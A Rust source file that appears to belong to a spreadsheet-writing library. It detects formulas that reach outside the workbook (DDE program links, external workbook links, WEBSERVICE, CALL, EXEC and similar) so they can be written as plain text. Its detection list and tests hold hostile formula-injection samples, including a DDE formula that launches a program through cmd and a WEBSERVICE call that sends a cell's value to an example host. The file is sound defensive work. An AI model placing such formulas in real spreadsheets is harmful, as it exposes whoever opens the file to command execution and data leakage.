//! Spots formulas that would make a spreadsheet program reach outside the file when it opens it.
//! They usually arrive inside a file from someone else, so they are written as plain text.

use crate::xlsx_write::{WriteBook, WriteValue, strip_forbidden};

/// Functions that fetch from the network or start code.
const OUTSIDE_FUNCTIONS: [&str; 11] = [
    "WEBSERVICE",
    "RTD",
    "DDE",
    "DDEAUTO",
    "CALL",
    "REGISTER",
    "REGISTER.ID",
    "EXEC",
    "IMAGE",
    "IMPORTDATA",
    "IMPORTXML",
];

/// True for links to other programs (`cmd|...`), other workbooks (`[1]Sheet!A1`) and the functions
/// above. Text inside double quotes is ignored.
pub(crate) fn reaches_outside(formula: &str) -> bool {
    // Judge what will be written: a control character hidden inside a name is dropped on the way out.
    let formula = strip_forbidden(formula);
    let mut quoted_text = false;
    let mut quoted_name = false;
    let mut word = String::new();
    let mut before = None;
    let mut brackets = 0u32;
    for c in formula.chars() {
        if c == '"' && !quoted_name {
            quoted_text = !quoted_text;
            word.clear();
            before = Some(c);
            continue;
        }
        if quoted_text {
            continue;
        }
        if c == '\'' {
            quoted_name = !quoted_name;
        }
        // A table column such as `Stock[Price]` follows a name. A workbook link does not.
        let follows_name =
            before.is_some_and(|b: char| b.is_alphanumeric() || b == '_' || b == ']');
        if c == '|' || (c == '[' && brackets == 0 && (quoted_name || !follows_name)) {
            return true;
        }
        brackets = match c {
            '[' => brackets.saturating_add(1),
            ']' => brackets.saturating_sub(1),
            _ => brackets,
        };
        if c == '(' && is_outside_function(&word) {
            return true;
        }
        if c.is_alphanumeric() || c == '.' || c == '_' {
            word.push(c);
        } else if !c.is_whitespace() {
            word.clear();
        }
        if !c.is_whitespace() {
            before = Some(c);
        }
    }
    false
}

fn is_outside_function(word: &str) -> bool {
    let upper = word.to_ascii_uppercase();
    let name = upper
        .trim_start_matches("_XLFN.")
        .trim_start_matches("_XLWS.");
    OUTSIDE_FUNCTIONS.contains(&name)
}

/// How many formulas in the book will be written as text, so a tool can tell the person.
pub fn formulas_kept_as_text(book: &WriteBook) -> usize {
    book.sheets
        .iter()
        .flat_map(|sheet| sheet.rows.iter().flatten())
        .filter(|cell| {
            matches!(&cell.value, WriteValue::Formula { formula, .. } if reaches_outside(formula))
        })
        .count()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn outside_links_are_found_and_ordinary_formulas_are_not() {
        for bad in [
            "cmd|'/c calc'!A1",
            "WEBSERVICE(\"http://example.com/\"&A1)",
            "_xlfn.WEBSERVICE (A1)",
            "SUM(1,[1]Sheet1!A1)",
            "'C:\\x\\[book.xlsx]Sheet1'!A1",
            "[1]!Name",
            "1+DDE(A1,B1,C1)",
            "WEBS\u{1}ERVICE(A1)",
        ] {
            assert!(reaches_outside(bad), "{bad}");
        }
        for fine in [
            "SUM(A1:B2)",
            "\"a|b\"&A1",
            "CONCAT(\"WEBSERVICE(\",A1)",
            "SUM(Stock[Price])",
            "SUM(Stock[[#This Row],[Price]])",
            "'Price list'!A1*2",
            "RECALL(A1)",
        ] {
            assert!(!reaches_outside(fine), "{fine}");
        }
    }
}
